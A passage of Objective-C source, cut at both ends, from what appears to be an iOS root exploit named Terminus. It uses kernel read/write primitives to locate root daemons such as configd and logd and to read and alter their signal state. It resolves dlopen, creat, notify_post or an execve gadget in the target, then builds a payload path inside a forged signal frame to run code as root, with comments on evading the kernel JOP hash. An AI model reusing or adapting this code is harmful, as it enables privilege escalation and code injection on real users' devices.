                PTHREAD_CREATE_DETACHED);
            int probeStatus = pthread_create(&probeThread, &probeAttributes,
                RSConfigdWakeThread, NULL);
            pthread_attr_destroy(&probeAttributes);
            for (int probeTick = 0; probeTick < 20; ++probeTick) {
                usleep(200000);
            }
            RSLog(logger,
                @"CONFIGD_SELFTEST status=%d dlopen=%d ready=%d store=%d loops=%u",
                probeStatus, gRSConfigdWakeDlopen, gRSConfigdWakeReady,
                gRSConfigdWakeStore, gRSConfigdWakeLoops);
            krw_kread_bulk_session_end();
            return NO;
        }
        BOOL forceNeonPath = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-path=neon"] || creatCall ||
            chdirCall || rootNotifyCall;
        BOOL forceX18Path = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-path=x18"];
        BOOL explicitGprPath = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-path=gpr"];
        /* The default root-payload path is the x[18..28] window: it has
         * 88 writable bytes, is preserved across signal delivery, and is not
         * covered by the kernel JOP hash. Short self/notify paths use x[6]. */
        BOOL useX18Path = !execCall && !forceNeonPath && (forceX18Path ||
            (!directNotifyCall && !captureCall && !explicitGprPath));
        BOOL useGprPath = !execCall && !forceNeonPath && !forceX18Path &&
            (directNotifyCall || captureCall || explicitGprPath);
        BOOL envProbeOnly = [NSProcessInfo.processInfo.arguments
            containsObject:@"--env-probe"];
        if (envProbeOnly) {
            RSLogEnvironmentProbe(logger);
            krw_kread_bulk_session_end();
            RSLog(logger, @"ENV_PROBE_DONE PASS");
            return YES;
        }
        gRSSelfProcFound = NO;
        gRSSelfPipeWoken = NO;
        memset(gRSSelfCapturedPath, 0, sizeof(gRSSelfCapturedPath));
        gRSSelfCaptureSeen = 0;
        gRSSelfCaptureNotifyStatus = -1;
        if (gRSSelfTest) {
            if (!RSStartSelfHelper()) {
                RSLog(logger, @"FAIL reason=self_helper_start error=%d",
                      errno);
                return NO;
            }
            RSLog(logger, @"SELF_HELPER started pid=%u", (unsigned)getpid());
        }
        uint64_t directProc = 0;
        uint32_t findPid = 0;
        for (NSString *argument in NSProcessInfo.processInfo.arguments) {
            if ([argument hasPrefix:@"--signal-proc="]) {
                NSString *hex = [argument substringFromIndex:
                    strlen("--signal-proc=")];
                directProc = strtoull(hex.UTF8String, NULL, 0);
            }
            if ([argument hasPrefix:@"--signal-find-pid="]) {
                findPid = (uint32_t)[[argument substringFromIndex:
                    strlen("--signal-find-pid=")] intValue];
            }
        }
        if (directProc == 0 && findPid != 0) {
            if (!RSScanPid(logger, info.kernelSlide, info.kernelBase,
                           findPid, &directProc) || directProc == 0) {
                return NO;
            }
        }
        if (directProc != 0) {
            if (!RSLoadDirectProc(logger, directProc)) return NO;
        } else if (!RSWalkRootProcs(logger, info.kernelSlide, info.kernelBase)) {
            RSLog(logger, @"FAIL reason=proc_scan error=%@",
                  gRSError ?: @"no root process found");
            return NO;
        }
        BOOL observeOnly = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-root-observe"];
        BOOL observeLight = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-observe-light"];
        BOOL clearPendingSignals = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-clear-pending"];
        int wantedThreadIndex = -1;
        NSString *wantedSymbol = nil;
        NSString *customChdirPath = nil;
        NSString *customCreatPath = nil;
        NSString *customProofPath = nil;
        int settleSeconds = 0;
        for (NSString *argument in NSProcessInfo.processInfo.arguments) {
            if ([argument hasPrefix:@"--signal-thread="]) {
                wantedThreadIndex = [[argument substringFromIndex:
                    strlen("--signal-thread=")] intValue];
            }
            if ([argument hasPrefix:@"--signal-symbol="]) {
                wantedSymbol = [argument substringFromIndex:
                    strlen("--signal-symbol=")];
            }
            if ([argument hasPrefix:@"--signal-chdir="]) {
                customChdirPath = [argument substringFromIndex:
                    strlen("--signal-chdir=")];
            }
            if ([argument hasPrefix:@"--signal-creat-path="]) {
                customCreatPath = [argument substringFromIndex:
                    strlen("--signal-creat-path=")];
            }
            if ([argument hasPrefix:@"--signal-proof-path="]) {
                customProofPath = [argument substringFromIndex:
                    strlen("--signal-proof-path=")];
            }
            if ([argument hasPrefix:@"--signal-settle="]) {
                settleSeconds = [[argument substringFromIndex:
                    strlen("--signal-settle=")] intValue];
            }
        }
        if (scanOnly) {
            RSLog(logger, @"SCAN_RESULT PASS roots=%u getuid=%u geteuid=%u",
                  gRSProcCount, (unsigned)getuid(), (unsigned)geteuid());
            if (!observeOnly) return YES;
        }

        RSProcEntry *entry = RSSelectTarget();
        if (!entry) {
            RSLog(logger,
                @"FAIL reason=no_safe_root_target candidates=logd,syslogd,configd,mobileassetd,dasd,assertiond,symptomsd,distnoted,usermanagerd,powerd,runningboardd");
            return NO;
        }
        if (!RSVerifyProcIdentity(entry)) {
            RSLog(logger,
                @"FAIL reason=target_identity_changed pid=%u name=%s error=%@",
                entry->pid, entry->name, gRSError ?: @"mismatch");
            return NO;
        }

        void *dlopenSymbol = dlsym(RTLD_DEFAULT, "dlopen");
        intptr_t localCacheSlide = 0;
        uint64_t localDlopen =
            (uint64_t)(uintptr_t)dlopenSymbol & kRSUserVAMask;
        if (!dlopenSymbol || !localDlopen ||
            !RSSlideForAddress(dlopenSymbol, &localCacheSlide) ||
            localCacheSlide < 0 ||
            (uint64_t)localCacheSlide > UINT32_MAX) {
            RSLog(logger,
                @"FAIL reason=local_symbol_resolution dlopen=0x%llx cache_slide=0x%llx",
                localDlopen, (uint64_t)localCacheSlide);
            return NO;
        }

        uint64_t targetTask = entry->proc + kRSProcTask;
        uint32_t targetSharedSlide = 0;
        if (!RSRead32(targetTask + kRSTaskSharedRegionSlide,
                      &targetSharedSlide, @"target shared-cache slide")) {
            RSLog(logger, @"FAIL reason=target_slide error=%@",
                  gRSError ?: @"unknown");
            return NO;
        }
        uint64_t targetDlopen = localDlopen - (uint64_t)localCacheSlide +
            targetSharedSlide;
        if (!RSIsUserPtr(targetDlopen)) {
            RSLog(logger,
                @"FAIL reason=target_symbol_range dlopen=0x%llx target_slide=0x%x",
                targetDlopen, targetSharedSlide);
            return NO;
        }
        uint64_t targetTrampoline = targetDlopen;
        if (execCall) {
            uint64_t localDlopenUnslid = localDlopen -
                (uint64_t)localCacheSlide;
            targetTrampoline = targetDlopen +
                (kRSExecvGadgetUnslid - localDlopenUnslid);
            RSLog(logger,
                @"EXEC_GADGET local_dlopen=0x%016llx local_slide=0x%llx local_dlopen_unslid=0x%016llx target_dlopen=0x%016llx target_slide=0x%x gadget_unslid=0x%016llx target_call=0x%016llx",
                localDlopen, (uint64_t)localCacheSlide, localDlopenUnslid,
                targetDlopen, targetSharedSlide, kRSExecvGadgetUnslid,
                targetTrampoline);
            if (!RSIsUserPtr(targetTrampoline)) {
                RSLog(logger,
                    @"FAIL reason=exec_target_range target=0x%llx target_slide=0x%x",
                    targetTrampoline, targetSharedSlide);
                return NO;
            }
        } else if (directNotifyCall || rootNotifyCall) {
            void *notifySymbol = dlsym(RTLD_DEFAULT, "notify_post");
            intptr_t notifySlide = 0;
            uint64_t localNotify =
                (uint64_t)(uintptr_t)notifySymbol & kRSUserVAMask;
            if (!notifySymbol || !localNotify ||
                !RSSlideForAddress(notifySymbol, &notifySlide) ||
                notifySlide < 0 || (uint64_t)notifySlide > UINT32_MAX) {
                RSLog(logger,
                    @"FAIL reason=notify_symbol_resolution notify=0x%llx slide=0x%llx",
                    localNotify, (uint64_t)notifySlide);
                return NO;
            }
            targetTrampoline = localNotify - (uint64_t)notifySlide +
                targetSharedSlide;
            RSLog(logger,
                @"NOTIFY_SYMBOL local=0x%016llx local_slide=0x%llx target_slide=0x%x target=0x%016llx",
                localNotify, (uint64_t)notifySlide, targetSharedSlide,
                targetTrampoline);
            if (!RSIsUserPtr(targetTrampoline)) {
                RSLog(logger,
                    @"FAIL reason=notify_target_range notify=0x%llx target_slide=0x%x",
                    targetTrampoline, targetSharedSlide);
                return NO;
            }
        } else if (creatCall || chdirCall) {
            const char *targetSymbolName = chdirCall ? "chdir" : "creat";
            void *targetSymbol = dlsym(RTLD_DEFAULT, targetSymbolName);
            intptr_t targetSymbolSlide = 0;
            uint64_t localTarget =
                (uint64_t)(uintptr_t)targetSymbol & kRSUserVAMask;
            if (!targetSymbol || !localTarget ||
                !RSSlideForAddress(targetSymbol, &targetSymbolSlide) ||
                targetSymbolSlide < 0 ||
                (uint64_t)targetSymbolSlide > UINT32_MAX) {
                RSLog(logger,
                    @"FAIL reason=call_symbol_resolution name=%s symbol=0x%llx slide=0x%llx",
                    targetSymbolName, localTarget,
                    (uint64_t)targetSymbolSlide);
                return NO;
            }
            targetTrampoline = localTarget - (uint64_t)targetSymbolSlide +
                targetSharedSlide;
            RSLog(logger,
                @"CALL_SYMBOL name=%s local=0x%016llx local_slide=0x%llx target_slide=0x%x target=0x%016llx",
                targetSymbolName, localTarget, (uint64_t)targetSymbolSlide,
                targetSharedSlide, targetTrampoline);
            if (!RSIsUserPtr(targetTrampoline)) {
                RSLog(logger,
                    @"FAIL reason=call_target_range name=%s target=0x%llx target_slide=0x%x",
                    targetSymbolName, targetTrampoline,
                    targetSharedSlide);
                return NO;
            }
        } else if (captureCall) {
            targetTrampoline =
                (uint64_t)(uintptr_t)&RSSelfCaptureTrampoline & kRSUserVAMask;
            RSLog(logger,
                @"CAPTURE_SYMBOL local_slide=0x%llx target_slide=0x%x target=0x%016llx",
                (uint64_t)localCacheSlide, targetSharedSlide, targetTrampoline);
        }

        NSString *home = NSHomeDirectory();
        NSString *normalized = home.stringByStandardizingPath;
        if ([normalized hasPrefix:@"/private/var/"]) {
            normalized = [normalized substringFromIndex:strlen("/private")];
        }
        NSString *container = normalized.lastPathComponent;
        if (container.length < 8 ||
            ![normalized hasPrefix:
                @"/var/mobile/Containers/Data/Application/"]) {
            RSLog(logger,
                @"FAIL reason=unexpected_home home=%@ normalized=%@",
                home, normalized);
            return NO;
        }
        NSString *docPath = [normalized stringByAppendingPathComponent:
            @"Documents/r"];
        NSError *directoryError = nil;
        if (![NSFileManager.defaultManager
                createDirectoryAtPath:docPath.stringByDeletingLastPathComponent
          withIntermediateDirectories:YES
                           attributes:nil
                                error:&directoryError]) {
            RSLog(logger, @"FAIL reason=documents_dir error=%@",
                  directoryError.localizedDescription ?: @"unknown");
            return NO;
        }
        if (chdirCall || creatCall) {
            NSString *tmpLink = [normalized
                stringByAppendingPathComponent:@"tmp/d"];
            char currentTarget[64] = {0};
            ssize_t currentLength = readlink(tmpLink.fileSystemRepresentation,
                currentTarget, sizeof(currentTarget) - 1);
            BOOL linkMatches = currentLength == (ssize_t)strlen("../Documents") &&
                memcmp(currentTarget, "../Documents",
                       (size_t)currentLength) == 0;
            if (!linkMatches) {
                unlink(tmpLink.fileSystemRepresentation);
                int linkResult = symlink("../Documents",
                    tmpLink.fileSystemRepresentation);
                RSLog(logger,
                    @"TMP_LINK path=%@ result=%d errno=%d",
                    tmpLink, linkResult, linkResult ? errno : 0);
            }
        }
        NSString *payloadPath = nil;
        uint8_t pathPayload[88] = {0};
        size_t payloadLength = 0;
        size_t pathWriteSize = 0;
        if (directNotifyCall) {
            static const char notifyName[] = "com.0xjohnny.Terminus.payload";
            payloadLength = strlen(notifyName);
            memcpy(pathPayload, notifyName, payloadLength);
            pathWriteSize = (payloadLength + 8) & ~(size_t)7;
            payloadPath = [NSString stringWithUTF8String:notifyName];
            RSLog(logger,
                @"PAYLOAD_CALL mode=notify_post name=%s len=%zu write_size=%zu target_call=0x%016llx",
                notifyName, payloadLength, pathWriteSize, targetTrampoline);
        } else if (rootNotifyCall) {
            static const char rootNotifyName[] =
                "com.0xjohnny.Terminus.rootproof";
            payloadLength = strlen(rootNotifyName);
            memcpy(pathPayload, rootNotifyName, payloadLength);
            pathWriteSize = (payloadLength + 8) & ~(size_t)7;
            payloadPath = [NSString stringWithUTF8String:rootNotifyName];
            RSLog(logger,
                @"PAYLOAD_CALL mode=notify_root name=%s len=%zu write_size=%zu target_call=0x%016llx",
                rootNotifyName, payloadLength, pathWriteSize,
                targetTrampoline);
        } else if (creatCall || chdirCall) {
            if (chdirCall && customChdirPath.length) {
                payloadPath = customChdirPath;
            } else if (creatCall && customCreatPath.length) {
                payloadPath = customCreatPath;
            } else if (chdirCall) {
                if (chdirContainer) {
                    payloadPath = container;
                } else if (chdirTmp) {
                    payloadPath = [container stringByAppendingPathComponent:@"tmp"];
                } else {
                    payloadPath = @"/var/mobile/Containers/Data/Application";
                }
            } else if (creatRelativeShort) {
                payloadPath = @"r";
            } else if (creatRelativeTmpR) {
                payloadPath = @"tmp/r";
            } else if (creatRelative) {
                payloadPath = [container stringByAppendingPathComponent:@"tmp/r"];
            } else if (creatInContainer) {
                NSString *temporaryDirectory = [normalized
                    stringByAppendingPathComponent:@"tmp"];
                NSError *tmpError = nil;
                if (![NSFileManager.defaultManager
                        createDirectoryAtPath:temporaryDirectory
                  withIntermediateDirectories:YES attributes:nil
                                       error:&tmpError]) {
                    RSLog(logger, @"FAIL reason=creat_tmp_dir error=%@",
                          tmpError.localizedDescription ?: @"unknown");
                    return NO;
                }
                payloadPath = [temporaryDirectory
                    stringByAppendingPathComponent:@"r"];
            } else {
                payloadPath = @"/var/tmp/terminus_root_proof";
            }
            if (creatCall && (creatRelative || creatRelativeShort ||
                              creatRelativeTmpR || creatInContainer)) {
                NSString *temporaryDirectory = [normalized
                    stringByAppendingPathComponent:@"tmp"];
                NSError *tmpError = nil;
                if (![NSFileManager.defaultManager
                        createDirectoryAtPath:temporaryDirectory
                  withIntermediateDirectories:YES attributes:nil
                                       error:&tmpError]) {
                    RSLog(logger, @"FAIL reason=creat_tmp_dir error=%@",
                          tmpError.localizedDescription ?: @"unknown");
                    return NO;
                }
            }
            const char *proofCString = payloadPath.fileSystemRepresentation;
            if (creatCall && customCreatPath.length && customProofPath.length) {
                unlink(customProofPath.fileSystemRepresentation);
            } else if (creatCall && proofCString && creatInContainer &&
                !creatRelative && !creatRelativeShort &&
                !creatRelativeTmpR) {
                unlink(proofCString);
            } else if (creatCall && creatRelativeShort) {
                unlink(docPath.fileSystemRepresentation);
            } else if (creatCall && creatRelativeTmpR) {
                NSString *absoluteTmpProof = [normalized
                    stringByAppendingPathComponent:@"tmp/r"];
                unlink(absoluteTmpProof.fileSystemRepresentation);
            }
            payloadLength = proofCString ? strlen(proofCString) : 0;
            if (!proofCString || payloadLength == 0 ||
                payloadLength + 1 > sizeof(pathPayload)) {
                RSLog(logger, @"FAIL reason=call_path_length length=%zu",
                      payloadLength);
                return NO;
            }
            memcpy(pathPayload, proofCString, payloadLength);
            pathWriteSize = (payloadLength + 8) & ~(size_t)7;
            if (pathWriteSize == 0 || pathWriteSize > sizeof(pathPayload)) {
                RSLog(logger, @"FAIL reason=call_path_write_size length=%zu",
                      payloadLength);
                return NO;
            }
            RSLog(logger,
                @"PAYLOAD_CALL mode=%s path=%@ len=%zu write_size=%zu target_call=0x%016llx container=%d relative=%d",
                chdirCall ? "chdir" : "creat", payloadPath, payloadLength,
                pathWriteSize, targetTrampoline, creatInContainer ? 1 : 0,
                (creatRelative || creatRelativeShort ||
                 creatRelativeTmpR) ? 1 : 0);
        } else if (captureCall) {
            payloadLength = strlen(kRSSelfCaptureName);
            memcpy(pathPayload, kRSSelfCaptureName, payloadLength);
            pathWriteSize = (payloadLength + 8) & ~(size_t)7;
            payloadPath = [NSString stringWithUTF8String:kRSSelfCaptureName];
            RSLog(logger,
                @"PAYLOAD_CALL mode=capture name=%s len=%zu write_size=%zu target_call=0x%016llx",
                kRSSelfCaptureName, payloadLength, pathWriteSize,
                targetTrampoline);
        } else if (execCall) {
            NSString *temporaryDirectory = [normalized stringByAppendingPathComponent:@"tmp"];
            NSError *tmpError = nil;
            if (![NSFileManager.defaultManager
                    createDirectoryAtPath:temporaryDirectory
              withIntermediateDirectories:YES attributes:nil error:&tmpError]) {
                RSLog(logger, @"FAIL reason=exec_tmp_dir error=%@",
                      tmpError.localizedDescription ?: @"unknown");
                return NO;
            }
            char executable[PATH_MAX] = {0};
            uint32_t executableSize = sizeof(executable);
            if (_NSGetExecutablePath(executable, &executableSize) != 0 ||
                executable[0] == '\0') {
                NSString *bundleExecutable =
                    [NSBundle.mainBundle executablePath];
                if (bundleExecutable.length == 0 ||
                    strlcpy(executable, bundleExecutable.fileSystemRepresentation,
                            sizeof(executable)) >= sizeof(executable)) {
                    RSLog(logger, @"FAIL reason=exec_executable_path");
                    return NO;
                }
            }
            NSString *symlinkPath = [temporaryDirectory
                stringByAppendingPathComponent:@"execve"];
            const char *symlinkCString = symlinkPath.fileSystemRepresentation;
            unlink(symlinkCString);
            if (symlink(executable, symlinkCString) != 0) {
                RSLog(logger,
                    @"FAIL reason=exec_symlink path=%@ target=%s errno=%d",
                    symlinkPath, executable, errno);
                return NO;
            }
            payloadPath = symlinkPath;
            payloadLength = strlen(symlinkCString);
            if (payloadLength == 0 || payloadLength + 1 > 88) {
                RSLog(logger,
                    @"FAIL reason=exec_path_length length=%zu max=87",
                    payloadLength);
                return NO;
            }
            memcpy(pathPayload, symlinkCString, payloadLength);
            pathWriteSize = (payloadLength + 8) & ~(size_t)7;
            if (pathWriteSize > sizeof(pathPayload)) {
                RSLog(logger,
                    @"FAIL reason=exec_path_write_size length=%zu",
                    pathWriteSize);
                return NO;
            }
            RSLog(logger,
                @"PAYLOAD_CALL mode=execve path=%@ exec=%s len=%zu write_size=%zu target_call=0x%016llx",
                symlinkPath, executable, payloadLength, pathWriteSize,
                targetTrampoline);
            /* Let filesystem-event consumers (fseventsd) drain the event
             * caused by creating the symlink before we snapshot a target. */
            usleep(2000000);
        } else {
            payloadPath = RSPrepareRootPayload(normalized, logger);
            if (!payloadPath) {
                RSLog(logger, @"FAIL reason=payload_prepare error=%@",
                      gRSError ?: @"unknown");
                return NO;
            }
            const char *payloadCString = payloadPath.fileSystemRepresentation;
            payloadLength = payloadCString ? strlen(payloadCString) : 0;
            if (!payloadCString || payloadLength == 0 ||
                payloadLength + 1 > sizeof(pathPayload)) {
                RSLog(logger, @"FAIL reason=payload_path_length length=%zu",
                      payloadLength);
                return NO;
            }
            memcpy(pathPayload, payloadCString, payloadLength);
            pathWriteSize = (payloadLength + 8) & ~(size_t)7;
            if (pathWriteSize == 0 || pathWriteSize > sizeof(pathPayload)) {
                RSLog(logger, @"FAIL reason=payload_write_size length=%zu",
                      payloadLength);
                return NO;
            }
        }
        RSLog(logger, @"PAYLOAD path=%@ len=%zu write_size=%zu doc=%@",
              payloadPath, payloadLength, pathWriteSize, docPath);
        if (settleSeconds > 0) {
            RSLog(logger, @"SETTLE seconds=%d", settleSeconds);
            sleep((unsigned)settleSeconds);
        }

        uint32_t originalCatch = 0, originalIgnore = 0, originalMask = 0;
        uint32_t originalSigonstack = 0, originalSiginfo = 0;
        if (!RSRead32(entry->proc + kRSProcSigcatch, &originalCatch,
                      @"original p_sigcatch") ||
            !RSRead32(entry->proc + kRSProcSigignore, &originalIgnore,
                      @"original p_sigignore") ||
            !RSRead32(entry->proc + kRSProcSigmask, &originalMask,
                      @"original p_sigmask") ||
            !RSRead32(entry->proc + kRSProcSigacts + kRSSigactsSigonstack,
                      &originalSigonstack, @"original ps_sigonstack") ||
            !RSRead32(entry->proc + kRSProcSigacts + kRSSigactsSiginfo,
                      &originalSiginfo, @"original ps_siginfo")) {
            RSLog(logger, @"FAIL reason=proc_signal_state_read error=%@",
                  gRSError ?: @"unknown");
            return NO;
        }

        int freeSignals[kRSMaxInjectThreads] = {0};
        uint64_t freeSigacts[kRSMaxInjectThreads] = {0};
        uint64_t freeTramps[kRSMaxInjectThreads] = {0};
        BOOL freeOwned[kRSMaxInjectThreads] = {0};
        unsigned freeSignalCount = 0;
        unsigned ownedSignalCount = 0;
        static const int reusableSignals[] = { SIGPIPE, SIGILL, SIGFPE };
        for (size_t index = 0;
             index < sizeof(reusableSignals) / sizeof(reusableSignals[0]);
             ++index) {
            int signal = reusableSignals[index];
            uint32_t bit = UINT32_C(1) << (signal - 1);
            if ((originalIgnore & bit) || !(originalCatch & bit)) continue;
            if ((originalSigonstack & bit)) continue;
            uint64_t act = 0, tramp = 0;
            if (!RSRead64(entry->proc + kRSProcSigacts +
                              (uint64_t)signal * 8ULL,
                          &act, @"reused ps_sigact") ||
                !RSRead64(entry->proc + kRSProcSigacts + kRSSigactsTramp +
                              (uint64_t)signal * 8ULL,
                          &tramp, @"reused ps_trampact")) {
                continue;
            }
            freeSignals[freeSignalCount] = signal;
            freeSigacts[freeSignalCount] = act;
            freeTramps[freeSignalCount] = tramp;
            freeOwned[freeSignalCount] = YES;
            ++freeSignalCount;
            ++ownedSignalCount;
            if (freeSignalCount == kRSMaxInjectThreads) break;
        }
        for (size_t index = 0;
             freeSignalCount < kRSMaxInjectThreads &&
             index < sizeof(kRSInjectedSignals) / sizeof(kRSInjectedSignals[0]);
             ++index) {
            int signal = kRSInjectedSignals[index];
            BOOL duplicate = NO;
            for (unsigned existing = 0; existing < freeSignalCount; ++existing) {
                if (freeSignals[existing] == signal) duplicate = YES;
            }
            if (duplicate) continue;
            uint64_t act = 0, tramp = 0;
            if (RSSignalFreeInProc(entry->proc, signal, originalCatch,
                                   originalSiginfo, &act, &tramp)) {
                freeSignals[freeSignalCount] = signal;
                freeSigacts[freeSignalCount] = act;
                freeTramps[freeSignalCount] = tramp;
                freeOwned[freeSignalCount] = NO;
                ++freeSignalCount;
            }
        }
        NSMutableString *freeSignalText = [NSMutableString string];
        for (unsigned i = 0; i < freeSignalCount; ++i) {
            [freeSignalText appendFormat:@"%s%d%@", i ? "," : "",
                freeSignals[i], freeOwned[i] ? @"*" : @""];
        }
        RSLog(logger,
            @"SIGNAL_SLOTS pid=%u name=%s proc=0x%016llx task=0x%016llx catch=0x%08x ignore=0x%08x mask=0x%08x sigonstack=0x%08x siginfo=0x%08x free=%u owned=%u free_signals=%@ target_slide=0x%x target_dlopen=0x%016llx target_call=0x%016llx direct_notify=%d payload_len=%zu payload=%@ doc=%@",
            entry->pid, entry->name, entry->proc, targetTask,
            originalCatch, originalIgnore, originalMask, originalSigonstack,
            originalSiginfo,
            freeSignalCount, ownedSignalCount, freeSignalText,
            targetSharedSlide, targetDlopen,
            targetTrampoline, directNotifyCall, payloadLength,
            payloadPath, docPath);
        uint64_t cwdVnode = 0, rootVnode = 0;
        BOOL cwdRead = RSRead64(entry->proc + 0x118, &cwdVnode,
                                @"target cwd vnode") &&
            RSRead64(entry->proc + 0x120, &rootVnode,
                     @"target root vnode");
        RSLog(logger,
            @"CWD_VNODE pid=%u name=%s read=%d cwd=0x%016llx root=0x%016llx",
            entry->pid, entry->name, cwdRead, cwdVnode, rootVnode);
        if (cwdRead && RSIsKernelPtr(cwdVnode) && (cwdVnode & 7ULL) == 0) {
            uint64_t cwdNamePtr = 0, cwdParent = 0;
            BOOL nameRead = RSRead64(cwdVnode + 0xb8, &cwdNamePtr,
                                     @"cwd v_name") &&
                RSRead64(cwdVnode + 0xc0, &cwdParent,
                         @"cwd v_parent");
            char cwdNameBytes[48] = {0};
            BOOL stringRead = NO;
            if (cwdNamePtr && RSIsKernelPtr(cwdNamePtr)) {
                stringRead = RSReadBytes(cwdNamePtr, cwdNameBytes,
                                         sizeof(cwdNameBytes) - 1,
                                         @"cwd name string");
                cwdNameBytes[sizeof(cwdNameBytes) - 1] = '\0';
            }
            RSLog(logger,
                @"CWD_INFO cwd=0x%016llx read=%d name_ptr=0x%016llx str_read=%d name=%.40s parent=0x%016llx",
                cwdVnode, nameRead, cwdNamePtr, stringRead,
                cwdNameBytes, cwdParent);
        }
        if (freeSignalCount == 0) {
            RSLog(logger, @"FAIL reason=no_free_signal_slots pid=%u",
                  entry->pid);
            return NO;
        }

        RSTargetThread targets[kRSMaxInjectThreads];
        memset(targets, 0, sizeof(targets));
        BOOL usedSignal[kRSMaxInjectThreads] = {0};
        unsigned chosen = 0, scanned = 0, readFailures = 0;

        uint64_t firstUthreadRaw = 0;
        if (!RSRead64(entry->proc + kRSProcUthlist, &firstUthreadRaw,
                      @"target first uthread")) {
            RSLog(logger, @"FAIL reason=uthlist_read error=%@",
                  gRSError ?: @"unknown");
            return NO;
        }
        uint64_t firstUthread = RSKernelPtr(firstUthreadRaw);
        uint64_t uthread = firstUthread;
        for (unsigned index = 0;
             index < kRSMaxScanThreads && RSIsKernelPtr(uthread) &&
             chosen < kRSMaxInjectThreads;
             ++index) {
            ++scanned;
            uint64_t nextRaw = 0;
            if (!RSRead64(uthread + kRSUthreadList, &nextRaw,
                          @"uthread list next")) {
                ++readFailures;
                break;
            }
            uint64_t thread = uthread - kRSThreadSize;
            uint64_t rawSaved = 0;
            uint32_t sigmask = 0, siglist = 0, threadState = 0;
            uint32_t stateWords[16] = {0};
            RSSavedState64 state = {0};
            NSString *symbol = @"?";
            BOOL ok = RSRead64(thread + kRSThreadMachineUserState, &rawSaved,
                               @"thread saved pointer") &&
                RSRead32(uthread + kRSUthreadSigmask, &sigmask,
                         @"thread uu_sigmask") &&
                RSRead32(uthread + kRSUthreadSiglist, &siglist,
                         @"thread uu_siglist") &&
                RSRead32(thread + kRSThreadState, &threadState,
                         @"thread state");
            if (ok && clearPendingSignals && siglist != 0) {
                if (RSWrite32(uthread + kRSUthreadSiglist, 0,
                              @"clear target pending siglist")) {
                    RSLog(logger,
                        @"CLEAR_PENDING index=%u uthread=0x%016llx old=0x%08x",
                        index, uthread, siglist);
                    siglist = 0;
                }
            }
            if (observeOnly && RSIsKernelPtr(thread)) {
                (void)RSReadBytes(thread + 0x1e0, stateWords,
                                  sizeof(stateWords),
                                  @"thread state window");
            }
            uint64_t saved = RSKernelPtr(rawSaved);
            uint64_t neonState = 0;
            uint64_t rawNeon = 0;
            BOOL readFailed = NO;
            BOOL neonRead = NO;
            if (ok && RSIsKernelPtr(saved)) {
                if (!RSReadBytes(saved, &state, sizeof(state),
                                 @"thread saved state")) {
                    readFailed = YES;
                    ok = NO;
                } else if (state.flavor != 0x15 ||
                           !RSIsUserPtr(state.pc & kRSUserVAMask) ||
                           !RSIsUserPtr(state.sp & kRSUserVAMask) ||
                           !state.jophash) {
                    ok = NO;
                } else {
                    symbol = RSTargetSymbolName(state.pc,
                        targetSharedSlide, (uint64_t)localCacheSlide);
                }
            } else if (!ok) {
                readFailed = YES;
                ok = NO;
            } else {
                readFailed = YES;
                ok = NO;
            }
            if (ok) {
                neonRead = RSRead64(thread + kRSThreadMachineUserState + 0x10,
                                    &rawNeon, @"thread neon pointer");
                if (!neonRead) {
                    readFailed = YES;
                    ok = NO;
                } else {
                    neonState = RSKernelPtr(rawNeon);
                    if (!RSIsKernelPtr(neonState) ||
                        neonState <= saved ||
                        neonState - saved > 0x180) {
                        ok = NO;
                    }
                }
            }
            if (!ok) {
                if (readFailed) ++readFailures;
                RSLog(logger,
                    @"THREAD_SKIP index=%u uthread=0x%016llx thread=0x%016llx saved_raw=0x%016llx flavor=0x%x pc=0x%016llx sp=0x%016llx jophash=0x%016llx raw_neon=0x%016llx neon=0x%016llx neon_read=%d thread_state=0x%08x sigmask=0x%08x siglist=0x%08x read_failed=%d ok=0",
                    index, uthread, thread, rawSaved, state.flavor,
                    state.pc, state.sp, state.jophash, rawNeon, neonState,
                    neonRead, threadState, sigmask, siglist, readFailed);
                if (observeOnly && !observeLight) {
                    RSProbeTaskThreads(logger, entry->proc, uthread, index);
                    RSProbeThreadLayout(logger, uthread, index);
                }
                if (readFailed && readFailures > 4) break;
            } else {
                BOOL blocked = RSSymbolLooksBlocked(symbol);
                int freeIndex = -1;
                BOOL selectedNeedsUnmask = NO;
                for (unsigned s = 0; s < freeSignalCount; ++s) {
                    uint32_t bit = UINT32_C(1) << (freeSignals[s] - 1);
                    if (usedSignal[s] || (siglist & bit) != 0 ||
                        (originalSigonstack & bit) != 0 ||
                        (gRSForgeProcRo && freeSignals[s] <= 25)) {
                        continue;
                    }
                    if (!freeOwned[s] && (sigmask & bit) != 0) continue;
                    selectedNeedsUnmask = freeOwned[s] && (sigmask & bit) != 0;
                    freeIndex = (int)s;
                    break;
                }
                BOOL symbolMatches = wantedSymbol.length == 0 ||
                    [symbol rangeOfString:wantedSymbol].location != NSNotFound;
                BOOL stateBlocked = RSThreadStateIsBlocked(threadState);
                BOOL canSelect = blocked && stateBlocked && symbolMatches &&
                    siglist == 0 && freeIndex >= 0 &&
                    (wantedThreadIndex < 0 ||
                     (int)index == wantedThreadIndex);
                uint64_t userSP = state.sp & kRSUserVAMask;
                uint64_t frameSP = 0, pathAddress = 0;
                if (canSelect) {
                    if (!RSIsUserPtr(userSP) || userSP <= 0x10000) {
                        canSelect = NO;
                    } else {
                        frameSP = (userSP - kRSUserSigframeSize -
                            kRSArmRedzoneLength) & ~0xfULL;
                        /* Empirically, iOS 27's frame is 0x10 larger than the
                         * XNU layout: with frameSP computed from 0x3d0, x[6]
                         * lands at frameSP+0xd0, not +0xe0. */
                        uint64_t pathFrameOffset = execCall ?
                            kRSPayloadPathOffset :
                            (useGprPath ? 0xd0 :
                            (useX18Path ? 0x130 : kRSPayloadPathOffset));
                        pathAddress = frameSP + pathFrameOffset;
                        if (frameSP < 0x10000 || frameSP >= userSP ||
                            frameSP + kRSUserSigframeSize > userSP ||
                            pathAddress + sizeof(pathPayload) >
                                frameSP + kRSUserSigframeSize ||
                            (useGprPath && pathWriteSize > 0x50) ||
                            (useX18Path && pathWriteSize > 0x58) ||
                            (execCall && payloadLength + 1 > 88) ||
                            (pathWriteSize > sizeof(pathPayload))) {
                            canSelect = NO;
                        }
                    }
                }
                if (canSelect) {
                    int signal = freeSignals[freeIndex];
                    uint64_t actAddress = entry->proc + kRSProcSigacts +
                        (uint64_t)signal * 8ULL;
